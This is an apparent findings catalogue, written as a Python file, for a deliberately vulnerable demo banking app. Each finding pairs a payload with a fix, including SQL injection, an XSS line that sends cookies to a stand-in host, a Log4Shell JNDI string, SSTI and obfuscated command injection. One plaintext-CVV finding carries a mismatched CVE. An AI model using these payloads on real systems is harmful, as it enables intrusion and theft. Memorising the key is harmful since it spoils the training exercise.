FINDINGS = []


def add(sev, title, cwe, cve, endpoint, payload, fix):
    FINDINGS.append({"sev": sev, "title": title, "cwe": cwe, "cve": cve,
                     "endpoint": endpoint, "payload": payload, "fix": fix})


add("Critical", "SQL injection pada login (auth bypass)", "CWE-89", "", "POST /login",
    "username=admin' /*&password=x", "Prepared statement + parameter binding")
add("Critical", "Cookie sesi tanpa tanda tangan dapat dipalsukan", "CWE-565", "", "Cookie lbsid",
    "lbsid=base64('1:admin:admin:0')", "Token acak server-side, verifikasi ke store")
add("Critical", "Remember-me hanya base64(user id)", "CWE-565", "", "Cookie remember",
    "remember=MQ== (uid 1)", "Token acak, terikat perangkat, dapat dicabut")
add("Critical", "JWT menerima alg=none", "CWE-347", "CVE-2015-9235", "POST /api/v1/login",
    '{"alg":"none"}.{"role":"admin"}.', "Whitelist algoritma + verifikasi signature")
add("Critical", "Registrasi menerima role dari klien", "CWE-915", "", "POST /register",
    "username=x&password=x&role=admin", "Server menetapkan role, verifikasi manual")
add("Critical", "Reset token dapat diprediksi (md5 email)", "CWE-330", "", "POST /forgot",
    "email=alice@mail.id -> token md5(email)[:16]", "Token acak 128-bit, sekali pakai, TTL")
add("Critical", "Reset token tidak pernah kedaluwarsa", "CWE-640", "", "POST /reset",
    "token=<lama>", "TTL 15 menit + invalidasi setelah dipakai")
add("Critical", "MFA dapat dilewati lewat header", "CWE-287", "", "GET /settings/security",
    "X-MFA-Verified: 1", "Status MFA dari sesi server, bukan header")
add("Critical", "Session fixation: token tidak dirotasi saat login", "CWE-384", "", "POST /login",
    "tetapkan lbsid sebelum login", "Rotasi token setelah autentikasi")
add("Critical", "OTP statis 4 digit tanpa rate limit", "CWE-307", "", "POST /otp",
    "uid=3&code=0000..9999", "OTP 6 digit, TTL, lockout")
add("High", "Enumerasi username pada login", "CWE-204", "", "POST /login",
    "username=alice vs username=zz", "Pesan error seragam")
add("High", "Tanpa rate limit pada login", "CWE-307", "", "POST /login",
    "1000 request paralel", "Throttle per IP+akun, CAPTCHA")
add("High", "Password disimpan MD5 tanpa salt", "CWE-916", "", "/debug",
    "0192023a7bbd73250516f069df18b500", "Argon2id/bcrypt + salt")
add("High", "Cookie tanpa HttpOnly/Secure/SameSite", "CWE-1004", "", "Set-Cookie",
    "lihat header respons", "HttpOnly; Secure; SameSite=Lax")
add("High", "Logout tidak menginvalidasi sesi server", "CWE-613", "", "GET /logout",
    "pakai ulang cookie lama", "Hapus sesi di server")
add("High", "Ganti password memakai uid dari form (IDOR)", "CWE-639", "", "POST /settings/password",
    "uid=6&password=x", "uid dari sesi, verifikasi password lama")
add("High", "Reset token ditampilkan di respons", "CWE-200", "", "POST /forgot",
    "lihat body respons", "Kirim lewat kanal terverifikasi saja")
add("High", "Kebijakan password tidak ada", "CWE-521", "", "POST /settings/password",
    "password=1", "Panjang minimum, cek breach list")
add("Medium", "Sesi tanpa kedaluwarsa", "CWE-613", "", "Cookie lbsid",
    "cookie lama tetap 200", "TTL absolut + idle timeout")
add("Medium", "Tidak ada lockout setelah OTP salah berulang", "CWE-307", "", "POST /otp",
    "20 percobaan", "Lockout + alert")
add("Medium", "Registrasi tanpa verifikasi email", "CWE-620", "", "POST /register",
    "email palsu diterima", "Double opt-in")
add("Low", "Kolom password tanpa autocomplete=off", "CWE-522", "", "GET /login",
    "-", "autocomplete=new-password")
add("Low", "Tidak ada CAPTCHA pada form login", "CWE-804", "", "GET /login",
    "-", "CAPTCHA adaptif")

add("Critical", "IDOR ringkasan rekening nasabah lain", "CWE-639", "", "GET /home?user=4",
    "?user=4", "Scope ke session uid")
add("Critical", "Stored XSS pada pesan masuk", "CWE-79", "", "GET /messages",
    "<img src=x onerror=fetch('//a.tld/'+document.cookie)>", "Encoding output + CSP")
add("High", "Reflected XSS pada pencarian global", "CWE-79", "", "GET /search?q=",
    "<script>alert(1)</script>", "Encoding + CSP")
add("High", "CRLF injection pada header hasil pencarian", "CWE-113", "", "GET /search?q=",
    "x%0d%0aX-Injected:%20yes", "Sanitasi nilai header")
add("High", "Notifikasi dapat dibaca lintas pengguna", "CWE-639", "", "GET /home?notif=1&user=4",
    "?notif=1&user=4", "Scope notifikasi ke pemilik")
add("Medium", "Saldo & produk ditampilkan tanpa masking", "CWE-200", "", "GET /home",
    "-", "Masking untuk sesi rendah")
add("Medium", "Dashboard mengekspos ID internal & versi build", "CWE-200", "", "GET /home",
    "-", "Hilangkan metadata internal")

add("Critical", "IDOR detail rekening (nomor + saldo)", "CWE-639", "", "GET /accounts/2",
    "/accounts/2 milik bob", "Cek kepemilikan")
add("Critical", "IDOR statement rekening (PDF/CSV)", "CWE-639", "", "GET /accounts/2/statement",
    "?id=2", "Otorisasi per objek")
add("Critical", "SQL injection pada filter rekening", "CWE-89", "", "GET /accounts?type=",
    "type=' UNION SELECT id,username,password,role,email,balance,api_key,ssn FROM users--",
    "Parameter binding")
add("Critical", "Path traversal pada unduhan statement", "CWE-22", "", "GET /accounts/statement?file=",
    "../../etc/passwd", "Canonical path + allowlist")
add("Critical", "Mass assignment saldo rekening", "CWE-915", "", "POST /accounts/1",
    "balance=999999999", "Whitelist kolom")
add("High", "IDOR sinkronisasi rekening bank lain", "CWE-639", "", "POST /accounts/sync",
    "account_id=2", "Cek pemilik")
add("High", "SSRF pada impor rekening via URL", "CWE-918", "", "POST /accounts/import",
    "url=http://169.254.169.254/latest/meta-data", "Allowlist domain + blok IP internal")
add("High", "XXE pada impor mutasi XML", "CWE-611", "CVE-2019-9670", "POST /accounts/import",
    '<!ENTITY x SYSTEM "/etc/passwd">', "defusedxml, matikan entity")
add("High", "CSV formula injection pada export", "CWE-1236", "", "GET /accounts/export",
    'name=="=HYPERLINK(\\"http://evil\\")"', "Prefix sel berbahaya")
add("High", "Rekening bank lain dapat di-unlink (CSRF)", "CWE-352", "", "GET /accounts/2/unlink",
    "-", "POST + token CSRF + cek pemilik")
add("Medium", "Enumerasi nomor rekening berurutan", "CWE-200", "", "GET /accounts/{id}",
    "id 1..7", "Gunakan identifier acak")
add("Low", "Halaman rekening membocorkan cabang & IBAN penuh", "CWE-200", "", "GET /accounts",
    "-", "Masking data")

add("Critical", "IDOR goal tabungan nasabah lain", "CWE-639", "", "GET /savings/3",
    "/savings/3 milik bob", "Cek kepemilikan")
add("Critical", "Setor tabungan nominal negatif", "CWE-20", "", "POST /savings/1/deposit",
    "amount=-5000000", "Validasi > 0")
add("Critical", "Tarik melebihi saldo goal", "CWE-840", "", "POST /savings/1/withdraw",
    "amount=999999999", "Cek saldo + lock")
add("Critical", "Bunga goal dapat diubah klien", "CWE-472", "", "POST /savings/new",
    "rate=99", "Server menetapkan rate")
add("Critical", "Mass assignment status goal", "CWE-915", "", "POST /savings/1/close",
    "status=active&balance=0", "Whitelist field")
add("High", "IDOR pencairan goal", "CWE-639", "", "POST /savings/3/withdraw",
    "id=3", "Cek pemilik")
add("High", "SQL injection pada nama goal", "CWE-89", "", "POST /savings/new",
    "name=x' OR 1=1--", "Binding")
add("High", "Stored XSS pada nama goal", "CWE-79", "", "POST /savings/new",
    "name=<svg onload=alert(1)>", "Encoding")
add("High", "Hapus goal orang lain lewat GET", "CWE-352", "", "GET /savings/3/close",
    "-", "POST + CSRF + cek pemilik")
add("Medium", "Perhitungan proyeksi bunga salah (double counting)", "CWE-682", "", "GET /savings/1",
    "-", "Unit test perhitungan")
add("Low", "Deadline goal tidak divalidasi", "CWE-20", "", "POST /savings/new",
    "deadline=1970-01-01", "Validasi tanggal")

add("Critical", "IDOR tagihan nasabah lain", "CWE-639", "", "GET /bills/4",
    "/bills/4 milik bob", "Cek kepemilikan")
add("Critical", "Bayar tagihan nominal negatif", "CWE-20", "", "POST /bills/1/pay",
    "amount=-3000000", "Validasi nominal")
add("Critical", "Pembayaran ganda tanpa idempotency", "CWE-837", "", "POST /bills/1/pay",
    "kirim 2x", "Idempotency key")
add("Critical", "Bayar tagihan milik orang lain (IDOR tulis)", "CWE-639", "", "POST /bills/4/pay",
    "id=4", "Cek pemilik")
add("Critical", "Autopay dapat diaktifkan untuk tagihan siapa pun", "CWE-639", "", "POST /bills/autopay",
    "id=4&autopay=1", "Cek pemilik")
add("High", "SQL injection pada pencarian biller", "CWE-89", "", "GET /bills?q=",
    "q=' UNION SELECT ...", "Binding")
add("High", "Stored XSS pada nama biller", "CWE-79", "", "POST /bills/import",
    "name=<img src=x onerror=alert(1)>", "Encoding")
add("High", "SSRF pada logo biller", "CWE-918", "", "POST /bills/import",
    "logo_url=file:///etc/passwd", "Allowlist skema/domain")
add("High", "CSV injection pada export tagihan", "CWE-1236", "", "GET /bills/export",
    'label="=cmd|/c calc"', "Escaping")
add("High", "Status tagihan dapat diubah dari form", "CWE-915", "", "POST /bills/1/pay",
    "status=paid&paid_at=2020-01-01", "Server menetapkan status")
add("Low", "Daftar biller membocorkan nomor pelanggan", "CWE-200", "", "GET /bills",
    "-", "Masking")
add("Low", "Tidak ada konfirmasi sebelum bayar", "CWE-620", "", "POST /bills/1/pay",
    "-", "Layar konfirmasi")

add("Critical", "IDOR detail kartu + CVV", "CWE-639", "", "GET /credit/3",
    "/credit/3 milik carol", "Masking + otorisasi")
add("Critical", "CVV disimpan dan ditampilkan plaintext", "CWE-311", "CVE-2021-44228",
    "GET /credit", "CVV tampil di UI dan /api/v1/cards", "Jangan simpan CVV (PCI DSS 3.2)")
add("Critical", "Bekukan kartu orang lain (IDOR)", "CWE-639", "", "GET /credit/3/freeze",
    "id=3", "Cek pemilik")
add("Critical", "Ubah PIN tanpa PIN lama", "CWE-620", "", "POST /credit/1/pin",
    "pin=000000", "Verifikasi PIN lama + OTP")
add("Critical", "Limit kartu dapat diubah klien", "CWE-915", "", "POST /credit/1/limit",
    "limit=999999999", "Persetujuan manual + audit")
add("Critical", "Transaksi kartu dapat dibaca lintas pengguna", "CWE-639", "", "GET /credit/3/txns",
    "card_id=3", "Scope ke pemilik")
add("High", "Statement kartu via path traversal", "CWE-22", "", "GET /credit/1/statement?file=",
    "../../data/lappung.db", "Canonical path")
add("High", "Nomor kartu penuh tercatat di log", "CWE-532", "", "/admin/audit",
    "lihat detail transaksi", "Masking di log")
add("High", "PAN diterima lewat query string", "CWE-598", "", "GET /credit?pan=4539...",
    "?pan=4539771200458891", "Jangan terima PAN di URL")
add("High", "Stored XSS pada nickname kartu", "CWE-79", "", "POST /credit/1/limit",
    "nickname=<img src=x onerror=alert(1)>", "Encoding")
add("High", "Pembayaran kartu tanpa idempotency (double charge)", "CWE-837", "", "POST /credit/1/pay",
    "2x request", "Idempotency key")
add("Medium", "Auto limit increase tanpa persetujuan", "CWE-840", "", "POST /credit/1/limit",
    "auto=1", "Persetujuan eksplisit")
add("Low", "Masa berlaku kartu ditampilkan penuh", "CWE-200", "", "GET /credit",
    "-", "Masking")

add("Critical", "IDOR detail pinjaman", "CWE-639", "", "GET /loans/2",
    "/loans/2 milik bob", "Cek kepemilikan")
add("Critical", "Setujui pinjaman tanpa peran (self-approval)", "CWE-862", "", "POST /loans/4/approve",
    "action=approve", "require_role(admin) + pemisahan tugas")
add("Critical", "Nominal pinjaman negatif", "CWE-20", "", "POST /loans/apply",
    "principal=-50000000", "Validasi > 0")
add("Critical", "Bunga pinjaman ditentukan klien", "CWE-472", "", "POST /loans/apply",
    "rate=0", "Hitung di server")
add("Critical", "Status pinjaman dari form (mass assignment)", "CWE-915", "", "POST /loans/apply",
    "status=approved", "Whitelist")
add("Critical", "Pencairan ganda pada pinjaman", "CWE-837", "", "POST /loans/1/approve",
    "2x approve", "State machine + idempotency")
add("High", "IDOR jadwal angsuran", "CWE-639", "", "GET /loans/2/payments",
    "loan_id=2", "Cek pemilik")
add("High", "SQL injection pada ID pinjaman", "CWE-89", "", "GET /loans/1 UNION SELECT...",
    "/loans/0 UNION SELECT ...", "Binding + cast int")
add("High", "Dokumen pinjaman dapat diunggah bebas tipe", "CWE-434", "", "POST /loans/1/docs",
    "file=shell.html", "Validasi MIME + scan")
add("High", "IDOR dokumen pinjaman (PII)", "CWE-639", "", "GET /loans/docs?file=",
    "slip-gaji-bob.pdf", "Otorisasi + signed URL")
add("High", "Bayar angsuran orang lain", "CWE-639", "", "POST /loans/2/pay",
    "loan_id=2", "Cek pemilik")
add("High", "Agunan & data pribadi terekspos tanpa auth", "CWE-200", "", "GET /api/v1/loans",
    "-", "Auth + minimisasi")
add("Medium", "Tenor tidak dibatasi", "CWE-20", "", "POST /loans/apply",
    "tenor=9999", "Batas produk")
add("Low", "Riwayat keputusan approver tidak ditampilkan", "CWE-778", "", "GET /loans/1",
    "-", "Audit trail")

add("Critical", "IDOR portofolio nasabah lain", "CWE-639", "", "GET /invest?user=4",
    "?user=4", "Scope uid")
add("Critical", "Beli saham dengan unit negatif", "CWE-20", "", "POST /invest/buy",
    "units=-100", "Validasi > 0")
add("Critical", "Jual melebihi kepemilikan (short selling)", "CWE-840", "", "POST /invest/sell",
    "units=999999", "Cek holdings")
add("Critical", "Harga eksekusi ditentukan klien", "CWE-472", "", "POST /invest/buy",
    "price=1", "Gunakan harga pasar server")
add("Critical", "Status order dapat diubah (mass assignment)", "CWE-915", "", "POST /invest/buy",
    "status=filled", "Whitelist")
add("High", "IDOR detail order", "CWE-639", "", "GET /invest/orders/3",
    "order 3 milik carol", "Cek pemilik")
add("High", "SQL injection pada simbol saham", "CWE-89", "", "GET /invest?symbol=",
    "symbol=' UNION SELECT ...", "Binding + allowlist simbol")
add("High", "SSRF pada feed harga (URL dari klien)", "CWE-918", "", "GET /invest/quote?src=",
    "src=http://2130706433:8080/admin", "Allowlist domain")
add("High", "SSTI pada catatan order", "CWE-1336", "", "POST /invest/buy",
    "note={{7*7}}", "Template statis")
add("High", "CSV injection export portofolio", "CWE-1236", "", "GET /invest/export",
    'symbol="=1+1"', "Escaping")
add("Low", "Harga delayed tanpa label", "CWE-1059", "", "GET /invest",
    "-", "Beri label delay")

add("Critical", "IDOR daftar kontak", "CWE-639", "", "GET /contacts?user=4",
    "?user=4", "Scope uid")
add("Critical", "Kontak dapat ditulis ke user lain", "CWE-639", "", "POST /contacts",
    "user_id=4&name=x", "Abaikan user_id klien")
add("Critical", "Hapus kontak siapa pun lewat GET (CSRF)", "CWE-352", "", "GET /contacts/1/delete",
    "-", "POST + CSRF + cek pemilik")
add("Critical", "Impor kontak mengeksekusi URL avatar (SSRF)", "CWE-918", "", "POST /contacts/import",
    "avatar_url=http://169.254.169.254/", "Allowlist + fetch server-side aman")
add("High", "Stored XSS pada nama kontak", "CWE-79", "", "POST /contacts",
    "name=<img src=x onerror=alert(1)>", "Encoding")
add("High", "SQL injection pencarian kontak", "CWE-89", "", "GET /contacts?q=",
    "q=%' OR 1=1--", "Binding")
add("High", "CSV injection export kontak", "CWE-1236", "", "GET /contacts/export",
    "note==cmd|' /c calc'!A0", "Escaping")
add("High", "Nomor telepon & email tanpa masking", "CWE-200", "", "GET /contacts",
    "-", "Masking untuk sesi rendah")
add("Low", "Label kontak tanpa batas panjang", "CWE-770", "", "POST /contacts",
    "note=10MB", "Batasi panjang")

add("Critical", "Transfer nominal negatif (saldo bertambah)", "CWE-20", "", "POST /transfer",
    "amount=-5000000", "Validasi > 0")
add("Critical", "Transfer melebihi saldo (overdraft)", "CWE-840", "", "POST /transfer",
    "amount=999999999", "Cek saldo + limit")
add("Critical", "Rekening sumber diambil dari form (IDOR)", "CWE-639", "", "POST /transfer",
    "from_account=2", "Ambil dari sesi")
add("Critical", "Race condition double spend", "CWE-362", "", "POST /transfer",
    "20 request paralel", "Transaksi DB + row lock")
add("Critical", "Tanpa idempotency (kirim ulang = bayar ulang)", "CWE-837", "", "POST /transfer/confirm",
    "2x submit", "Idempotency key")
add("Critical", "Command injection pada generator bukti transfer", "CWE-78", "", "GET /transfer/1/receipt",
    "template=x;id", "subprocess tanpa shell")
add("Critical", "SSTI pada template memo transfer", "CWE-1336", "", "POST /transfer",
    "note={{lipsum.__globals__['os'].popen('id').read()}}", "Template statis")
add("Critical", "Bypass filter command injection (obfuscation)", "CWE-78", "", "GET /transfer/1/receipt",
    "e\\c\\h\\o$IFS-e$IFS'\\x69\\x64'|/???/\\b**\\h", "Validasi semantik, bukan blacklist")
add("High", "IDOR bukti transfer", "CWE-639", "", "GET /transfer/3/receipt",
    "id=3", "Cek pemilik")
add("High", "SSRF pada pratinjau bukti (URL klien)", "CWE-918", "", "GET /transfer/lookup?url=",
    "url=http://2852039166/latest/meta-data/", "Allowlist + blok IP privat")
add("High", "Open redirect setelah transfer", "CWE-601", "", "POST /transfer?next=",
    "next=//evil.tld", "Allowlist path relatif")
add("High", "CSRF pada konfirmasi transfer", "CWE-352", "", "POST /transfer/confirm",
    "-", "Token CSRF")
add("High", "Kurs mata uang dapat dimanipulasi", "CWE-472", "", "POST /transfer",
    "currency=USD&rate=1", "Rate dari server")
add("High", "Export riwayat transfer rawan CSV formula", "CWE-1236", "", "GET /transfer/export",
    'note="=HYPERLINK(...)"', "Escaping")
add("Medium", "Biaya transfer dapat dihapus", "CWE-840", "", "POST /transfer",
    "fee=0", "Fee dihitung server")
add("Medium", "Log transfer menyalin input mentah (log injection)", "CWE-117", "", "POST /transfer",
    "note=x%0a[INFO]%20admin%20login", "Strukturkan log")
add("Medium", "Nomor rekening tujuan tidak divalidasi", "CWE-20", "", "POST /transfer",
    "to_account=abc", "Validasi format + name matching")
add("Low", "Halaman konfirmasi membocorkan nama pemilik rekening", "CWE-200", "", "POST /transfer/confirm",
    "-", "Name matching resmi")

add("Critical", "Stored XSS pada isi pesan", "CWE-79", "", "GET /messages/2",
    "<img src=x onerror=alert(1)>", "Encoding + CSP")
add("Critical", "IDOR pesan nasabah lain", "CWE-639", "", "GET /messages?user=4",
    "?user=4", "Scope uid")
add("Critical", "Lampiran dapat diunggah bebas (RCE via HTML/SVG)", "CWE-434", "", "POST /messages/compose",
    "attachment=x.html", "Validasi tipe + Content-Disposition")
add("Critical", "Path traversal unduhan lampiran", "CWE-22", "", "GET /messages/1/attachment?file=",
    "../../../app.py", "Canonical path")
add("High", "IDOR lampiran pesan", "CWE-639", "", "GET /messages/2/attachment",
    "id=2", "Cek pemilik")
add("High", "SSRF pada link preview", "CWE-918", "", "POST /messages/preview",
    "url=http://127.1:8080/admin", "Allowlist + blok internal")
add("High", "HTML injection pada subjek (email spoof)", "CWE-79", "", "POST /messages/compose",
    "subject=<a href=//evil>Reset</a>", "Encoding")
add("High", "CSV injection pada export pesan", "CWE-1236", "", "GET /messages/export",
    "subject==1+1", "Escaping")
add("Medium", "Tidak ada validasi pengirim (spoofing)", "CWE-290", "", "POST /messages/compose",
    "sender=cs@lappungbank.my.id", "Sender dari server")
add("Low", "Status baca dapat diubah lewat GET", "CWE-352", "", "GET /messages/1?read=1",
    "-", "POST + CSRF")

add("Critical", "Mass assignment profil (role/balance)", "CWE-915", "", "POST /settings/profile",
    "role=admin&balance=999999999", "Whitelist field")
add("Critical", "Mass assignment email/phone tanpa verifikasi", "CWE-620", "", "POST /settings/profile",
    "email=attacker@evil.tld", "Verifikasi ulang")
add("Critical", "Impersonasi tanpa audit", "CWE-778", "", "GET /admin/impersonate?uid=3",
    "uid=3", "Fitur terpisah + audit + persetujuan")
add("Critical", "API key terekspos di UI dan API", "CWE-200", "", "GET /settings",
    "api_key di JSON profil", "Vault + masking")
add("Critical", "Rotasi API key lewat GET (CSRF)", "CWE-352", "", "GET /settings/apikeys?rotate=1",
    "-", "POST + konfirmasi")
add("Critical", "Sesi semua pengguna dapat dilihat & dicabut", "CWE-639", "", "GET /settings/sessions",
    "-", "Hanya sesi sendiri")
add("High", "Ganti password tanpa password lama", "CWE-620", "", "POST /settings/password",
    "old=&new=x", "Verifikasi password lama")
add("High", "Perubahan 2FA bisa dimatikan tanpa OTP", "CWE-620", "", "POST /settings/security",
    "mfa=0", "Wajib OTP untuk mematikan MFA")
add("High", "Avatar upload tanpa validasi tipe", "CWE-434", "", "POST /settings/profile",
    "avatar=shell.svg", "Validasi + serve attachment")
add("High", "SSRF pada impor avatar dari URL", "CWE-918", "", "POST /settings/profile",
    "avatar_url=http://169.254.169.254/", "Allowlist")
add("High", "Data pribadi (SSN, DOB) ditampilkan penuh", "CWE-200", "", "GET /settings",
    "-", "Masking")
add("High", "Perubahan nomor HP tanpa OTP", "CWE-620", "", "POST /settings/profile",
    "phone=0811...", "OTP ke nomor lama")
add("Low", "Halaman pengaturan membocorkan versi library", "CWE-200", "", "GET /settings",
    "-", "Hilangkan versi")

add("Critical", "Admin lewat cookie role", "CWE-565", "", "GET /admin",
    "Cookie: role=admin", "Jangan percaya cookie peran")
add("Critical", "Admin lewat X-Forwarded-For", "CWE-290", "", "GET /admin",
    "X-Forwarded-For: 10.0.0.5", "Hanya proxy tepercaya")
add("Critical", "Admin lewat X-Original-URL / X-Rewrite-URL", "CWE-290", "", "GET /home",
    "X-Original-URL: /admin", "Matikan override path")
add("Critical", "Admin lewat X-Internal-User", "CWE-290", "", "GET /admin",
    "X-Internal-User: admin", "Hapus kepercayaan header internal")
add("Critical", "Backup database dapat diunduh", "CWE-552", "", "GET /backup/lappung.db",
    "-", "Simpan di luar webroot")
add("Critical", "SQL console eksekusi bebas", "CWE-89", "", "GET /debug/sql?q=",
    "q=select * from users", "Hapus endpoint")
add("High", "Ubah peran user tanpa CSRF", "CWE-352", "", "POST /admin/users/3/role",
    "role=admin", "Token CSRF + audit")
add("High", "Hapus user tanpa konfirmasi", "CWE-620", "", "POST /admin/users/6/delete",
    "id=6", "Soft delete + audit")
add("High", "SQL injection pada export admin", "CWE-89", "", "GET /admin/export?table=",
    "table=users where 1=1--", "Allowlist tabel")
add("High", "Audit log dapat dimanipulasi (log injection)", "CWE-117", "", "POST /admin/settings",
    "note=x%0a[INFO]%20ok", "Escape newline")
add("High", "Konfigurasi sensitif terekspos di /admin/settings", "CWE-200", "", "GET /admin/settings",
    "SMTP password, JWT secret", "Secret manager + masking")
add("Medium", "Export berisi data pribadi tanpa masking", "CWE-200", "", "GET /admin/export",
    "-", "Minimisasi data")
add("Low", "Panel admin menampilkan versi & build", "CWE-200", "", "GET /admin",
    "-", "Hilangkan metadata")

add("Critical", "API user tanpa autentikasi (hash, SSN, api key)", "CWE-306", "", "GET /api/v1/users/1",
    "-", "Auth + otorisasi")
add("Critical", "API transfer menerima uid dari body", "CWE-639", "", "POST /api/v1/transfers",
    '{"user_id":3,"amount":-5000000}', "Ambil uid dari token")
add("Critical", "GraphQL tanpa auth + BOLA", "CWE-639", "", "POST /api/v2/graphql",
    '{"query":"{ user(id:1){ password ssn } }"}', "Authz per resolver")
add("Critical", "JWT tidak memvalidasi exp/aud", "CWE-613", "", "Authorization: Bearer ...",
    "token kedaluwarsa tetap diterima", "Validasi exp/aud/iss")
add("High", "BOLA pada /api/v1/accounts", "CWE-639", "", "GET /api/v1/accounts?user=4",
    "?user=4", "Scope token")
add("High", "GraphQL introspection terbuka", "CWE-200", "", "GET /api/v2/graphql",
    "{__schema{types{name}}}", "Matikan introspection di produksi")
add("High", "Rate limit API tidak ada", "CWE-770", "", "POST /api/v1/login",
    "10k request", "Quota per key")
add("Medium", "CORS wildcard dengan credentials", "CWE-942", "", "OPTIONS /api/v1/me",
    "Origin: https://evil.tld", "Allowlist origin")
add("Medium", "Error API membocorkan stack trace", "CWE-209", "", "GET /api/v1/users/abc",
    "-", "Error generik")
add("Low", "Versi API tidak di-deprecate", "CWE-1059", "", "GET /api/v1",
    "-", "Kebijakan versi")

add("Critical", "CVE-2026-129496 - PHP timezone cache use-after-free (RCE)", "CWE-416",
    "CVE-2026-129496", "GET /legacy/php-status?tz=",
    "tz=Asia/Jakrta&vars=1500", "Upgrade PHP >= 8.2.36/8.3.37/8.4.28/8.5.13")
add("Critical", "CVE-2021-44228 - Log4Shell pada field log", "CWE-502", "CVE-2021-44228",
    "POST /admin/settings", "note=${jndi:ldap://attacker.tld/a}", "Upgrade log4j >= 2.17.1")
add("Critical", "CVE-2022-22965 - Spring4Shell data binding", "CWE-94", "CVE-2022-22965",
    "POST /settings/profile",
    "class.module.classLoader.resources.context.parent.pipeline.first.pattern=x",
    "Upgrade Spring / binding allowlist")
add("Critical", "CVE-2017-5638 - Struts2 OGNL injection", "CWE-917", "CVE-2017-5638",
    "POST /messages/compose", "Content-Type: %{(#cmd='id').(#p=new java.lang.ProcessBuilder(#cmd))}",
    "Upgrade Struts")
add("Critical", "CVE-2023-34362 - MOVEit SQL injection", "CWE-89", "CVE-2023-34362",
    "GET /bills?q=", "q=x'; SELECT * FROM users--", "Patch MOVEit + binding")
add("Critical", "CVE-2024-3400 - PAN-OS command injection", "CWE-78", "CVE-2024-3400",
    "GET /legacy/panos?SESSID=", "SESSID=../../../../opt/;id", "Patch PAN-OS")
add("Critical", "CVE-2021-41773 - Apache path traversal", "CWE-22", "CVE-2021-41773",
    "GET /accounts/statement?file=", "/.%2e/.%2e/.%2e/etc/passwd", "Upgrade Apache 2.4.51")
add("Critical", "CVE-2024-4577 - PHP-CGI argument injection", "CWE-78", "CVE-2024-4577",
    "GET /legacy/php?%ADd+allow_url_include%3d1", "?%ADd+auto_prepend_file%3dphp://input",
    "Upgrade PHP / matikan CGI")
add("Critical", "CVE-2020-1938 - Ghostcat AJP file read", "CWE-22", "CVE-2020-1938",
    "GET /legacy/ajp?file=", "file=WEB-INF/web.xml", "Tutup port AJP")
add("Critical", "CVE-2021-26855 - Exchange SSRF", "CWE-918", "CVE-2021-26855",
    "GET /transfer/lookup?url=", "url=http://127.0.0.1:8080/owa/auth/x.js", "Patch Exchange")
add("High", "CVE-2023-4966 - Citrix Bleed token leak", "CWE-125", "CVE-2023-4966",
    "GET /settings/sessions", "Host: target; lihat token", "Patch NetScaler")
add("High", "CVE-2022-1388 - F5 iControl auth bypass", "CWE-306", "CVE-2022-1388",
    "POST /admin/users/3/role", "X-F5-Auth-Token: any", "Patch BIG-IP")
add("High", "CVE-2023-44487 - HTTP/2 rapid reset (DoS)", "CWE-400", "CVE-2023-44487",
    "RST_STREAM flood", "10k stream reset", "Patch server + rate limit")
add("High", "CVE-2019-11043 - PHP-FPM underflow RCE", "CWE-787", "CVE-2019-11043",
    "GET /legacy/php?path=", "path=/index.php%0a", "Upgrade PHP-FPM")
add("High", "Header Host dipakai menyusun link reset (poisoning)", "CWE-644", "", "POST /forgot",
    "Host: evil.tld", "Pakai konfigurasi base URL")
add("High", "Tidak ada CSP / X-Frame-Options (clickjacking)", "CWE-1021", "", "GET /home",
    "-", "CSP + frame-ancestors")
add("High", "Tidak ada HSTS / HTTPS", "CWE-319", "", "http://",
    "-", "TLS + HSTS + redirect")
add("Medium", "robots.txt membocorkan path admin", "CWE-200", "", "GET /robots.txt",
    "/admin /debug /backup", "Jangan daftarkan path sensitif")
add("Medium", "Server banner membocorkan versi", "CWE-200", "", "GET /",
    "Server: LappungBank/2.0.0 (Werkzeug)", "Sembunyikan versi")
add("Medium", "Directory listing pada folder upload", "CWE-548", "", "GET /uploads/",
    "-", "Matikan listing")
add("Medium", "Metode HTTP berbahaya diaktifkan (PUT/DELETE)", "CWE-650", "", "PUT /uploads/x",
    "-", "Allowlist metode")
add("Low", "Komentar HTML menyisakan build info", "CWE-200", "", "GET /home",
    "<!-- LappungBank 2.0.0 -->", "Hapus komentar")
add("Low", "Tanpa header Referrer-Policy", "CWE-200", "", "GET /",
    "-", "Referrer-Policy: no-referrer")
add("Low", "Tanpa header X-Content-Type-Options", "CWE-693", "", "GET /",
    "-", "nosniff")


add("Critical", "OAuth redirect_uri divalidasi hanya prefix match (pencurian authorization code)", "CWE-601", "", "GET /oauth/authorize",
    "redirect_uri=https://fintech-demo.example.evil.tld/cb", "Cocokkan redirect_uri persis (exact match)")
add("Critical", "client_secret mitra fintech-demo bocor di bundel front-end", "CWE-540", "", "GET /assets/app.js",
    "demo_client_secret di app.js", "Simpan secret di server, jangan di klien")
add("High", "Scope OAuth dinaikkan di endpoint token tanpa re-consent (eskalasi)", "CWE-269", "", "POST /oauth/token",
    "scope=transfers:write saat tukar code", "Kunci scope ke yang disetujui nasabah")
add("High", "Authorization code dapat dipakai ulang & tanpa kedaluwarsa (replay)", "CWE-294", "", "POST /oauth/token",
    "code=<lama> dipakai 2x", "Code sekali pakai + TTL pendek")
add("Medium", "Parameter state OAuth tidak diwajibkan/diverifikasi (login CSRF)", "CWE-352", "", "GET /oauth/authorize",
    "otorisasi tanpa state", "Wajibkan & verifikasi state")
add("Low", "app.js membocorkan host API internal dan port legacy", "CWE-200", "", "GET /assets/app.js",
    "API_BASE, legacy...:8443", "Jangan tanam endpoint internal di klien")
add("Low", "sitemap.xml memetakan subdomain untuk recon", "CWE-200", "", "GET /sitemap.xml",
    "partner/api/ib.lappungbank.my.id", "Batasi sitemap ke halaman publik")
add("Low", "Lowongan karier menyebut portal staf internal", "CWE-200", "", "GET /karier/staf-it",
    "staff.lappungbank.my.id", "Jangan sebut sistem internal di publik")
